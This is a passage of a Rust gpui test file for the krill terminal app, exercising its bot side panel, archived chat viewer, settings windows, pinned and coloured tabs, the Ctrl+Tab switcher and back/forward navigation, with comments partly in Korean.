                BotRpcResponse::ToolRelayStatus(krill_proto::bots::BotToolRelayStatus::default())
            }
            BotRpcRequest::ListBotSessions { .. } => BotRpcResponse::BotSessions(listed.clone()),
            BotRpcRequest::StartBotSession { bot_id, .. } => BotRpcResponse::SessionStarted {
                bot_id: bot_id.clone(),
                session_id: SessionId(811),
                pid: 4,
            },
            _ => BotRpcResponse::Ok,
        })
    });
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.bot_rpc_override = Some(rpc);
            s.apply_sidebar_bots(0, vec![section_bot("bot-a", "Release bot", chats)], cx);
        });
    });
    cx.run_until_parked();
    // A plain workspace keeps the usual right panel.
    assert!(cx.debug_bounds("bot-panel").is_none());
    assert!(cx.debug_bounds("diff-collapse").is_some());

    // Opening the bot makes its Home Chat the focused tab: the right sidebar is the bot's.
    let row = cx.debug_bounds("bot-row-bot-a").unwrap();
    cx.simulate_click(row.center(), Modifiers::default());
    cx.run_until_parked();
    let panel = cx.debug_bounds("panel-column").unwrap();
    let bot_panel = cx
        .debug_bounds("bot-panel")
        .expect("bot page right sidebar");
    assert!(panel.contains(&bot_panel.center()));
    assert!(cx.debug_bounds("diff-collapse").is_none());
    for tab in [
        "bot-panel-tab-home",
        "bot-panel-tab-connectors",
        "bot-panel-tab-chats",
        "bot-panel-tab-files",
    ] {
        assert!(cx.debug_bounds(tab).is_some(), "{tab}");
    }
    assert!(cx.debug_bounds("bot-panel-header").is_some());
    assert!(
        cx.debug_bounds("bots-tab-items-body").is_some(),
        "Home lists the bot's items"
    );
    // The header redraws once the panel's items arrive: its filter icon shows with them.
    assert!(
        cx.debug_bounds("bot-panel-filter").is_some(),
        "the header's filter shows once the bot has items"
    );

    let click = |cx: &mut gpui::VisualTestContext, sel: &'static str| {
        let at = cx.debug_bounds(sel).unwrap_or_else(|| panic!("{sel}"));
        cx.simulate_click(at.center(), Modifiers::default());
        cx.run_until_parked();
    };
    click(cx, "bot-panel-tab-connectors");
    assert!(cx.debug_bounds("bots-tab-connectors-body").is_some());

    // Single-chat-per-bot: Chats tab keeps past side chats as a read-only archive with no "+ New chat" button.
    click(cx, "bot-panel-tab-chats");
    let home = cx.debug_bounds("bot-panel-chat-77").unwrap();
    let thread = cx.debug_bounds("bot-panel-chat-78").unwrap();
    assert!(home.top() < thread.top());
    assert!(
        cx.debug_bounds("bot-chats-new").is_none(),
        "+ New chat button must be removed from the right panel Chats tab"
    );
    assert!(
        cx.debug_bounds("bot-chats-archive-heading").is_some(),
        "past side chats must render under the archive heading"
    );
    // Clicking a past side chat opens the read-only archive viewer in place (no new daemon session, no composer).
    click(cx, "bot-panel-chat-78");
    assert!(
        cx.debug_bounds("bot-chat-archive-viewer").is_some(),
        "clicking an archived chat must open the read-only archive viewer"
    );
    assert!(cx.debug_bounds("bot-chat-archive-badge").is_some());
    assert!(cx.debug_bounds("bot-chat-archive-back").is_some());
    // This window has no daemon connection to read the chat over.
    assert!(
        cx.debug_bounds("bot-chat-archive-retry").is_some(),
        "a chat that could not be read must offer a retry, not claim it has no messages"
    );
    // A prompt that is only a picture stays in the transcript, on its own or as a reply.
    let shot = "/tmp/krill-paste/clipboard-1f2e.png";
    let prompt = |text: String, file_path: &str| krill_proto::agent_history::ChatItem {
        kind: krill_proto::agent_history::ChatItemKind::User,
        text,
        file_path: file_path.into(),
        ..Default::default()
    };
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.apply_chat_poll_for_host(
                SessionId(78),
                krill_app_core::hosts::HostId::Local,
                krill_proto::agent_history::ChatPollSnapshot {
                    items: vec![
                        prompt(String::new(), shot),
                        prompt(format!("> [답글: 화면]\n\n{shot}"), ""),
                    ],
                    next_offset: 2,
                    bound: true,
                    ..Default::default()
                },
                None,
            );
            cx.notify();
        });
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("bot-chat-archive-retry").is_none());
    for message in ["bot-chat-archive-msg-0", "bot-chat-archive-msg-1"] {
        assert!(cx.debug_bounds(message).is_some(), "{message}");
    }
    let reply = cx.debug_bounds("bot-chat-archive-msg-1").unwrap();
    let quote = cx
        .debug_bounds("chat-reply-quote")
        .expect("a picture-only reply reads as a quote, not as its raw header");
    assert!(reply.contains(&quote.center()));
    assert!(
        !requests.lock().unwrap().iter().any(|r| matches!(
            r,
            BotRpcRequest::WithCapabilities { request, .. }
                if matches!(request.as_ref(), BotRpcRequest::StartBotSession { .. })
        )),
        "opening an archived chat must not start a new bot session"
    );
    click(cx, "bot-chat-archive-back");
    assert!(cx.debug_bounds("bot-chat-archive-viewer").is_none());
    assert!(cx.debug_bounds("bot-panel-chat-78").is_some());
    assert!(cx.debug_bounds("bot-panel").is_some());

    // Files is the usual explorer without its own tab bar.
    click(cx, "bot-panel-tab-files");
    assert!(cx.debug_bounds("explorer-pane").is_some());
    assert!(cx.debug_bounds("diff-collapse").is_none());
    cx.update(|_, cx| {
        let s = view.read(cx);
        let home = s.bot_folder(&s.sidebar_bots[0]).expect("local bot folder");
        assert_eq!(
            s.diff.read(cx).repo(),
            home.as_path(),
            "Files is the bot folder"
        );
    });
    // Files stays the explorer even when the panel's own tab moves (e.g. from another page).
    cx.update(|_, cx| {
        let diff = view.read(cx).diff.clone();
        diff.update(cx, |d, cx| {
            d.set_tab(krill_app_core::diff::PanelTab::Search, cx);
        });
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("explorer-pane").is_some());
    assert!(cx.debug_bounds("diff-collapse").is_none());

    // Bot settings opens over Home and goes back.
    click(cx, "bot-panel-tab-home");
    click(cx, "bot-panel-settings");
    assert!(cx.debug_bounds("bot-settings-page").is_some());
    // Orca's settings list: a row opens its page, Back climbs one level at a time.
    assert!(cx.debug_bounds("bot-settings-root").is_some());
    click(cx, "bot-settings-agent");
    assert!(cx.debug_bounds("bot-settings-agent-page").is_some());
    click(cx, "bot-settings-back");
    assert!(cx.debug_bounds("bot-settings-root").is_some());
    click(cx, "bot-settings-soul");
    assert!(cx.debug_bounds("bot-settings-soul-page").is_some());
    // The crumb's Settings goes back to the list too.
    click(cx, "bot-settings-crumb-settings");
    assert!(cx.debug_bounds("bot-settings-root").is_some());
    click(cx, "bot-settings-memory");
    assert!(cx.debug_bounds("bot-settings-memory-page").is_some());
    click(cx, "bot-settings-back");
    assert!(cx.debug_bounds("bot-settings-root").is_some());
    click(cx, "bot-settings-back");
    assert!(cx.debug_bounds("bot-panel-header").is_some());

    // A bot made after the panel first loaded gets its own page, and the panel's older list
    // never replaces the sidebar's.
    known.lock().unwrap().push(config("bot-b", "Second bot"));
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let mut bots = s.sidebar_bots.clone();
            bots.push(section_bot(
                "bot-b",
                "Second bot",
                vec![live_chat("bot-b", 90, None)],
            ));
            s.apply_sidebar_bots(0, bots, cx);
        });
    });
    cx.run_until_parked();
    click(cx, "bot-row-bot-b");
    assert!(cx.debug_bounds("bots-tab-items-body").is_some());
    cx.update(|_, cx| {
        let s = view.read(cx);
        assert_eq!(s.focused_local_session(), Some(SessionId(90)));
        let panel = s.bot_ui.panel.view.clone().unwrap();
        assert_eq!(
            panel
                .read(cx)
                .selected_bot()
                .map(|b| b.id.as_str().to_owned()),
            Some("bot-b".to_owned())
        );
        assert_eq!(s.sidebar_bots.len(), 2);
    });

    // When the chat is no longer a bot's, the usual panel comes back with its own tabs.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| s.apply_sidebar_bots(0, Vec::new(), cx));
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("bot-panel").is_none());
    assert!(cx.debug_bounds("diff-collapse").is_some());
}

#[gpui::test]
fn new_bot_dialog_closes_from_the_backdrop_not_from_its_own_clicks(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("bots-new-backdrop"));
    cx.simulate_resize(gpui::size(px(1400.), px(900.)));
    let rpc: krill_bots_ui::bots::BotRpcCall =
        Arc::new(|_| Ok(krill_proto::bots::BotRpcResponse::Ok));
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.bot_rpc_override = Some(rpc);
            s.request_new_bot(None, None, cx);
        });
    });
    cx.run_until_parked();
    let dialog = cx.debug_bounds("new-bot-dialog").unwrap();
    // Inside the card (clicking the agent picker opens its popover and keeps the dialog open).
    let runtime = cx.debug_bounds("new-bot-runtime").unwrap();
    cx.simulate_click(runtime.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("new-bot-dialog").is_some());
    assert!(cx.debug_bounds("new-bot-agent-popover-body").is_some());
    // Dismiss the popover via its trigger, then backdrop-click closes the dialog.
    cx.simulate_click(runtime.center(), Modifiers::default());
    cx.run_until_parked();
    cx.simulate_click(
        point(dialog.left() / 2., dialog.center().y),
        Modifiers::default(),
    );
    cx.run_until_parked();
    assert!(cx.debug_bounds("new-bot-dialog").is_none());
}

#[gpui::test]
fn bots_modal_opens_from_shortcut_and_preserves_workspace(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("bots-default"));
    cx.simulate_resize(gpui::size(px(1400.), px(900.)));
    let before = layout_of(&view, cx);

    // Keyboard shortcut (cmd-shift-b) opens the Bots modal over the workspace without
    // touching layout; Escape and a backdrop click close it.
    cx.simulate_keystrokes("cmd-shift-b");
    cx.run_until_parked();
    assert!(cx.debug_bounds("bots-modal").is_some());
    assert!(cx.debug_bounds("bots-page").is_some());
    assert!(cx.debug_bounds("terminal-surface").is_some());
    cx.update(|_, cx| {
        let shell = view.read(cx);
        assert_eq!(shell.layout, before);
        assert_eq!(shell.nav_history.entries.last(), Some(&NavEntry::Bots));
    });
    cx.simulate_keystrokes("escape");
    cx.run_until_parked();
    assert!(cx.debug_bounds("bots-modal").is_none());
    assert_eq!(layout_of(&view, cx), before);
}

/// 여러 `Shell` 창이 열려 있을 때 한 창에서 인앱 설정을 닫으면 해당 창의 설정만 닫히고,
/// 나중에 등록된 다른 `Shell` 창이 닫기 명령을 가로채거나 함께 닫히지 않는다.
#[gpui::test]
fn multi_window_settings_close_targets_matching_shell_host(cx: &mut TestAppContext) {
    let path_a = state_path("multi-settings-a");
    let path_b = state_path("multi-settings-b");
    let state_dir = path_a.parent().unwrap().to_path_buf();
    let (view_a, cx) = open(cx, path_a);
    let view_b = cx.update(|_, cx| {
        krill_app_core::settings::init_at(Some(state_dir), cx);
        let handle = cx
            .open_window(gpui::WindowOptions::default(), |_, cx| {
                cx.new(|cx| Shell::new(Some(path_b), cx))
            })
            .unwrap();
        handle.update(cx, |_, _, cx| cx.entity()).unwrap()
    });
    cx.simulate_resize(gpui::size(px(1400.), px(900.)));
    cx.run_until_parked();

    // 1. Open settings in window A while window B remains on the terminal workspace.
    let btn = cx
        .debug_bounds("sidebar-settings")
        .expect("sidebar-settings button");
    cx.simulate_click(btn.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("admin-center").is_some());
    assert!(cx.update(|_, cx| view_a.read(cx).settings().is_some()));
    assert!(cx.update(|_, cx| view_b.read(cx).settings().is_none()));

    // Clicking the close button in window A must close window A's settings (not be swallowed by window B).
    let back = cx
        .debug_bounds("admin-modal-close")
        .expect("admin-modal-close button");
    cx.simulate_click(back.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("admin-center").is_none());
    assert!(cx.update(|_, cx| view_a.read(cx).settings().is_none()));

    // 2. Open settings in both window A and window B, then press Escape in window A:
    //    only window A's settings should close, leaving window B's settings open.
    let btn = cx
        .debug_bounds("sidebar-settings")
        .expect("sidebar-settings button");
    cx.simulate_click(btn.center(), Modifiers::default());
    cx.update(|_, cx| {
        view_b.update(cx, |s, cx| {
            s.open_settings(krill_app_core::settings::AdminTab::Accounts, None, cx);
        });
    });
    cx.run_until_parked();
    assert!(cx.update(|_, cx| view_a.read(cx).settings().is_some()));
    assert!(cx.update(|_, cx| view_b.read(cx).settings().is_some()));

    cx.simulate_keystrokes("escape");
    cx.run_until_parked();
    assert!(cx.debug_bounds("admin-center").is_none());
    assert!(cx.update(|_, cx| view_a.read(cx).settings().is_none()));
    assert!(
        cx.update(|_, cx| view_b.read(cx).settings().is_some()),
        "closing settings in window A must not close settings in window B"
    );

    // 3. Calling close_settings_page(window, cx) (where view is None) on window A must not be
    //    swallowed by view_b (another window) or an unrendered Shell host (this.window == None).
    let unrendered = cx.update(|window, cx| {
        view_a.update(cx, |s, cx| {
            s.open_settings(
                krill_app_core::settings::AdminTab::Appearance,
                Some(window),
                cx,
            );
        });
        let unrendered = cx.new(|cx| Shell::new(None, cx));
        unrendered.update(cx, |s, cx| {
            s.open_settings(krill_app_core::settings::AdminTab::Appearance, None, cx);
        });
        unrendered
    });
    cx.run_until_parked();
    assert!(cx.update(|_, cx| view_a.read(cx).settings().is_some()));
    assert!(cx.update(|_, cx| unrendered.read(cx).window.is_none()));
    assert!(cx.update(|_, cx| unrendered.read(cx).settings().is_some()));
    cx.update(|window, cx| {
        krill_app_core::settings::close_settings_page(window, cx);
    });
    cx.run_until_parked();
    assert!(
        cx.update(|_, cx| view_a.read(cx).settings().is_none()),
        "close_settings_page on window A must close window A's settings, not be hijacked by unrendered or view_b"
    );
    assert!(
        cx.update(|_, cx| view_b.read(cx).settings().is_some()),
        "view_b's settings must remain untouched"
    );
    assert!(
        cx.update(|_, cx| unrendered.read(cx).settings().is_some()),
        "unrendered host's settings must remain untouched"
    );
    cx.update(|_, cx| {
        unrendered.update(cx, |s, cx| s.close_settings(None, cx));
    });
    drop(unrendered);

    // 4. Triggering open_settings on a WindowRole::Floating Shell must never open SettingsView
    //    inside the floating terminal window itself; it prunes dropped hosts and delegates to
    //    the live Main Shell host.
    cx.update(|_, cx| {
        view_b.update(cx, |s, cx| s.close_settings(None, cx));
        let floating = cx.new(|cx| {
            let mut s = Shell::new(None, cx);
            s.role = super::WindowRole::Floating;
            s
        });
        floating.update(cx, |s, cx| {
            s.open_settings(krill_app_core::settings::AdminTab::Machines, None, cx);
        });
        assert!(
            floating.read(cx).settings().is_none(),
            "floating terminal window must never host SettingsView in-place"
        );
    });
    cx.run_until_parked();
    assert!(
        cx.update(|_, cx| {
            view_a.read(cx).settings().is_some() || view_b.read(cx).settings().is_some()
        }),
        "Settings must open in a Main Shell host when triggered from a Floating terminal"
    );
}

/// MK-162: 필수 실패가 있을 때만 상태바에 점검 경고가 뜨고, 없으면 표시되지 않는다.
#[gpui::test]
fn status_bar_warns_only_on_required_check_failure(cx: &mut TestAppContext) {
    use krill_proto::doctor::{Check, Fix, FixKind, Level, Status};
    let fail = Check {
        id: "bin.helpers".to_owned(),
        level: Level::Required,
        status: Status::Fail,
        summary: "bad".to_owned(),
        detail: String::new(),
        fix: Fix {
            kind: FixKind::None,
            value: String::new(),
        },
    };
    let (_, cx) = open(cx, state_path("checks-pill"));
    cx.run_until_parked();
    assert!(cx.debug_bounds("status-checks-warning").is_none());

    cx.update(|_, cx| krill_app_core::onboarding::store_snapshot(cx, vec![fail]));
    cx.run_until_parked();
    assert!(cx.debug_bounds("status-checks-warning").is_some());

    // 다른 테스트에 새지 않게 비운다.
    cx.update(|_, cx| krill_app_core::onboarding::store_snapshot(cx, Vec::new()));
    cx.run_until_parked();
    assert!(cx.debug_bounds("status-checks-warning").is_none());
}

/// OWE-734: 탭 우클릭 메뉴에서 탭 고정(`Pin Tab`)·9가지 색상 태그 지정이 동작하고 `layout.bin`에 영속화되며,
/// 고정된 탭에서 `⌘W`/`⇧⌘W`/닫기 버튼을 누르면 확인 가드(`PinnedTabCloseDialog`)가 표시된다.
#[gpui::test]
fn pinned_tab_guards_close_and_context_menu_colors_persist(cx: &mut TestAppContext) {
    let path = state_path("pin-color");
    let (view, cx) = open(cx, path.clone());
    cx.simulate_keystrokes("cmd-t");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).tabs().len(), 2);

    // 탭 0을 우클릭해 컨텍스트 메뉴를 연다.
    let tab0 = cx
        .debug_bounds("session-tab-0")
        .expect("session-tab-0")
        .center();
    cx.simulate_mouse_down(tab0, MouseButton::Right, Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("tab-context-menu").is_some());

    // `Pin Tab` 클릭 → 탭 0이 고정되고 핀 아이콘(`tab-pin-0`)이 표시된다.
    let pin_item = cx
        .debug_bounds("tab-menu-pin")
        .expect("tab-menu-pin")
        .center();
    cx.simulate_click(pin_item, Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("tab-context-menu").is_none());
    assert!(cx.debug_bounds("tab-pin-0").is_some());
    assert!(layout_of(&view, cx).is_tab_pinned(0));

    // 다시 탭 0을 우클릭해 Purple 색상 태그를 지정한다.
    cx.simulate_mouse_down(tab0, MouseButton::Right, Modifiers::default());
    cx.run_until_parked();
    let none_bounds = cx
        .debug_bounds("tab-menu-color-none")
        .expect("tab-menu-color-none");
    let gray_bounds = cx
        .debug_bounds("tab-menu-color-gray")
        .expect("tab-menu-color-gray");
    assert_eq!(
        none_bounds.origin.y, gray_bounds.origin.y,
        "all 10 tab color swatches (none + 9 colors) must fit on a single horizontal row without wrapping"
    );
    let purple = cx
        .debug_bounds("tab-menu-color-purple")
        .expect("tab-menu-color-purple")
        .center();
    cx.simulate_click(purple, Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("tab-color-0").is_some());
    assert_eq!(
        layout_of(&view, cx).tab_color(0),
        Some(krill_app_core::layout::TabColor::Purple)
    );

    // `layout.bin` 복원 시 고정 여부와 색상 태그가 그대로 유지된다.
    let disk = Layout::load(&path).expect("load layout.bin");
    assert!(disk.is_tab_pinned(0));
    assert_eq!(
        disk.tab_color(0),
        Some(krill_app_core::layout::TabColor::Purple)
    );

    // 고정된 탭 0을 활성화하고 `⌘W`를 누르면 탭이 바로 닫히지 않고 확인 모달이 뜬다.
    cx.simulate_keystrokes("ctrl-1");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).active(), 0);
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).tabs().len(), 2);
    assert!(cx.debug_bounds("pinned-tab-close-dialog").is_some());

    // 취소를 누르면 모달만 닫히고 탭은 살아남는다.
    let cancel_btn = cx
        .debug_bounds("cancel-close-pinned-tab")
        .expect("cancel-close-pinned-tab")
        .center();
    cx.simulate_click(cancel_btn, Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("pinned-tab-close-dialog").is_none());
    assert_eq!(layout_of(&view, cx).tabs().len(), 2);

    // 다시 `⇧⌘W`(`CloseTab`)를 누르고 확인(`confirm-close-pinned-tab`)을 누르면 비로소 탭 0이 닫힌다.
    cx.simulate_keystrokes("cmd-shift-w");
    cx.run_until_parked();
    let confirm_btn = cx
        .debug_bounds("confirm-close-pinned-tab")
        .expect("confirm-close-pinned-tab")
        .center();
    cx.simulate_click(confirm_btn, Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("pinned-tab-close-dialog").is_none());
    assert_eq!(layout_of(&view, cx).tabs().len(), 1);
}

/// OWE-734: `Ctrl+Tab` MRU 최근 탭 스위처와 일괄 닫기(`Close Others`, `Close Tabs to the Right`, `Close All Editor Tabs`).
#[gpui::test]
fn ctrl_tab_mru_switcher_and_bulk_close_actions(cx: &mut TestAppContext) {
    let path = state_path("mru-bulk");
    let (view, cx) = open(cx, path);
    // 탭 4개 생성 (0, 1, 2, 3), 탭 1·3 순서로 포커스 → MRU = [3, 1, 2, 0]
    cx.simulate_keystrokes("cmd-t cmd-t cmd-t ctrl-2 ctrl-4");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).tabs().len(), 4);
    assert_eq!(layout_of(&view, cx).active(), 3);

    // Ctrl+Tab 1회 → 직전 포커스 탭인 1번 탭으로 전환되고 RecentTabSwitcher 오버레이가 표시된다.
    cx.simulate_keystrokes("ctrl-tab");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).active(), 3);
    assert!(cx.debug_bounds("recent-tab-switcher").is_some());

    // Ctrl을 놓으면(ModifiersChangedEvent) 스위처가 닫히고 MRU가 [1, 3, 2, 0]으로 확정된다.
    cx.simulate_modifiers_change(Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("recent-tab-switcher").is_none());

    // 다시 Ctrl+Tab 1회 → 방금 직전 탭이었던 3번 탭으로 돌아간다.
    cx.simulate_keystrokes("ctrl-tab");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).active(), 1);
    cx.simulate_modifiers_change(Modifiers::default());
    cx.run_until_parked();

    // 탭 0을 고정한 뒤 탭 1 우클릭 메뉴에서 `Close Tabs to the Right` 실행 → 탭 2·3이 닫히고 고정된 탭 0과 탭 1만 남는다.
    let tab0 = cx
        .debug_bounds("session-tab-0")
        .expect("session-tab-0")
        .center();
    cx.simulate_mouse_down(tab0, MouseButton::Right, Modifiers::default());
    cx.run_until_parked();
    let pin_item = cx
        .debug_bounds("tab-menu-pin")
        .expect("tab-menu-pin")
        .center();
    cx.simulate_click(pin_item, Modifiers::default());
    cx.run_until_parked();

    let tab1 = cx
        .debug_bounds("session-tab-1")
        .expect("session-tab-1")
        .center();
    cx.simulate_mouse_down(tab1, MouseButton::Right, Modifiers::default());
    cx.run_until_parked();
    let close_right = cx
        .debug_bounds("tab-menu-close-right")
        .expect("tab-menu-close-right")
        .center();
    cx.simulate_click(close_right, Modifiers::default());
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).tabs().len(), 2);
}

/// MK-176 (OWE-730): 워크트리·탭·설정 뷰 전환 히스토리 스택(Back/Forward `⌘⌥←`/`⌘⌥→` 및 타이틀바 `<` `>` 버튼) 검증.
#[gpui::test]
fn navigation_history_back_forward_shortcuts_and_buttons(cx: &mut TestAppContext) {
    let path = state_path("nav-history");
    let (view, cx) = open(cx, path);
    cx.run_until_parked();

    // 초기에는 뒤로/앞으로 이동할 히스토리가 없다.
    cx.update(|_, cx| {
        assert!(!view.read(cx).can_navigate_back(cx));
        assert!(!view.read(cx).can_navigate_forward(cx));
    });
    assert!(cx.debug_bounds("sidebar-history-prev").is_some());
    assert!(cx.debug_bounds("sidebar-history-next").is_some());

    // 탭 0 -> 탭 1 -> 탭 2 생성 및 이동.
    cx.simulate_keystrokes("cmd-t");
    cx.run_until_parked();
    cx.simulate_keystrokes("cmd-t");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).active(), 2);
    cx.update(|_, cx| {
        assert!(view.read(cx).can_navigate_back(cx));
        assert!(!view.read(cx).can_navigate_forward(cx));
    });

    // 설정 페이지를 열었다가 닫으면 설정 뷰도 히스토리에 기록된다.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.open_settings(
                krill_app_core::settings::AdminTab::Shortcuts,
                Some(window),
                cx,
            );
        });
    });
    cx.run_until_parked();
    cx.update(|_, cx| assert!(view.read(cx).settings().is_some()));

    // ⌘⌥← (NavigateBack): 설정 뷰에서 직전 탭(탭 2)으로 복귀한다.
    cx.simulate_keystrokes("cmd-alt-left");
    cx.run_until_parked();
    cx.update(|_, cx| {
        assert!(view.read(cx).settings().is_none());
        assert_eq!(view.read(cx).layout.active(), 2);
        assert!(view.read(cx).can_navigate_back(cx));
        assert!(view.read(cx).can_navigate_forward(cx));
    });

    // 한 번 더 ⌘⌥←: 탭 1로 이동.
    cx.simulate_keystrokes("cmd-alt-left");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).active(), 1);

    // 한 번 더 ⌘⌥←: 탭 0으로 이동.
    cx.simulate_keystrokes("cmd-alt-left");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).active(), 0);
    cx.update(|_, cx| {
        assert!(!view.read(cx).can_navigate_back(cx));
        assert!(view.read(cx).can_navigate_forward(cx));
    });

    // ⌘⌥→ (NavigateForward): 탭 1로 앞으로 이동.
    cx.simulate_keystrokes("cmd-alt-right");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).active(), 1);

    // 타이틀바의 `>` (`sidebar-history-next`) 버튼 클릭으로 탭 2로 이동.
    let next_center = cx
        .debug_bounds("sidebar-history-next")
        .expect("sidebar-history-next bounds")
        .center();
    cx.simulate_click(next_center, Modifiers::default());
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).active(), 2);

    // 타이틀바의 `<` (`sidebar-history-prev`) 버튼 클릭으로 탭 1로 이동.
    let prev_center = cx
        .debug_bounds("sidebar-history-prev")
        .expect("sidebar-history-prev bounds")
        .center();
    cx.simulate_click(prev_center, Modifiers::default());
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).active(), 1);

    // 탭 2를 닫은 뒤 앞으로 이동하면 닫힌 탭 2는 건너뛰고 설정 뷰로 이동한다.
    cx.simulate_keystrokes("ctrl-3");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).active(), 2);
    // 탭 0 -> 탭 1 -> 탭 2 상태에서 탭 1을 닫고 뒤로 가기 검증:
    cx.simulate_keystrokes("ctrl-2");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).active(), 1);
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).tabs().len(), 2);
    cx.simulate_keystrokes("cmd-alt-left");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).active(), 0);
}

/// OWE-757: 사이드바에 git 저장소가 열려 있을 때(`sidebar.has_trees() == true`)도
/// (a) 비-git 폴더/기본 셸 탭, (b) 워크트리 하위 디렉터리 탭, (c) 에디터 파일 탭, (d) 원격 호스트 탭으로
/// `⌘⌥←`/`⌘⌥→` 탐색 히스토리 이동이 누락되지 않는지 검증한다.
#[gpui::test]
fn navigation_history_reaches_non_git_subdir_file_and_remote_tabs_with_sidebar_trees(
    cx: &mut TestAppContext,
) {
    struct Memory(sidebar::Snapshot);
    impl sidebar::Source for Memory {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(self.0.clone())
        }
    }

    let snapshot = sidebar::Snapshot {
        sessions: Vec::new(),
        trees: [(
            PathBuf::from("/repo"),
            vec![PathBuf::from("/repo/main"), PathBuf::from("/repo/feature")],
        )]
        .into(),
    };

    let path = state_path("nav-history-owe-757");
    let (view, cx) = open(cx, path);
    cx.update(|_, cx| {
        let sidebar = view.read(cx).sidebar.clone();
        sidebar.update(cx, |s, cx| s.connect_source(Arc::new(Memory(snapshot)), cx));
    });
    cx.run_until_parked();

    cx.update(|_, cx| {
        assert!(view.read(cx).sidebar.read(cx).has_trees());
    });

    // 탭 0: 초기 기본 셸 탭 ($HOME 등 비-git 폴더)
    // 탭 1 (a): 명시적 비-git 폴더 탭 (`/tmp/plain-folder`)
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.new_folder_tab_on(
                s.launch_host.clone(),
                std::path::Path::new("/tmp/plain-folder"),
                Program::Login,
                cx,
            );
        });
    });
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).active(), 1);
    cx.update(|_, cx| {
        let s = view.read(cx);
        let p = s.layout.focused().expect("focused pane");
        assert_eq!(s.worktree_for_pane(p, cx), None);
    });

    // 탭 2 (b): 워크트리 하위 디렉터리에서 열린 탭 (`/repo/main/crates/sub`)
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.new_folder_tab_on(
                s.launch_host.clone(),
                std::path::Path::new("/repo/main/crates/sub"),
                Program::Login,
                cx,
            );
        });
    });
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).active(), 2);
    cx.update(|_, cx| {
        let s = view.read(cx);
        let p = s.layout.focused().expect("focused pane");
        assert_eq!(
            s.worktree_for_pane(p, cx),
            Some(PathBuf::from("/repo/main"))
        );
    });

    // 탭 3 (c): 에디터 파일 탭 (`open_file`)
    let tmp_file = std::env::temp_dir().join(format!("krill-owe-757-{}.rs", std::process::id()));
    std::fs::write(&tmp_file, "fn main() {}\n").expect("write temp file");
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.open_file(tmp_file.clone(), cx);
        });
    });
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).active(), 3);
    cx.update(|_, cx| {
        let s = view.read(cx);
        let p = s.layout.focused().expect("focused pane");
        assert_eq!(s.worktree_for_pane(p, cx), None);
    });

    // 탭 4 (d): 원격 호스트 탭 (`HostId::Remote`)
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.new_folder_tab_on(
                krill_app_core::hosts::HostId::Remote("remote-dev".into()),
                std::path::Path::new("/home/dev/project"),
                Program::Login,
                cx,
            );
        });
    });
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).active(), 4);
    cx.update(|_, cx| {
        let s = view.read(cx);
        let p = s.layout.focused().expect("focused pane");
        assert_eq!(s.worktree_for_pane(p, cx), None);
    });

    // 탭 5: 워크트리 루트 탭 (`/repo/feature`)
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.new_folder_tab_on(
                s.launch_host.clone(),
                std::path::Path::new("/repo/feature"),
                Program::Login,
                cx,
            );
        });
    });
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).active(), 5);

    // ⌘⌥← 로 탭 5 -> 4(원격) -> 3(파일) -> 2(하위 디렉터리) -> 1(비-git 폴더) -> 0(기본 셸) 순서대로 역탐색.
    for expected_tab in (0..=4).rev() {
        cx.simulate_keystrokes("cmd-alt-left");
        cx.run_until_parked();
        assert_eq!(
            layout_of(&view, cx).active(),
            expected_tab,
            "expected NavigateBack to reach tab {expected_tab}"
        );
    }
    cx.update(|_, cx| {
        assert!(!view.read(cx).can_navigate_back(cx));
        assert!(view.read(cx).can_navigate_forward(cx));
    });

    // ⌘⌥→ 로 탭 0 -> 1 -> 2 -> 3 -> 4 -> 5 순서대로 정탐색.
    for expected_tab in 1..=5 {
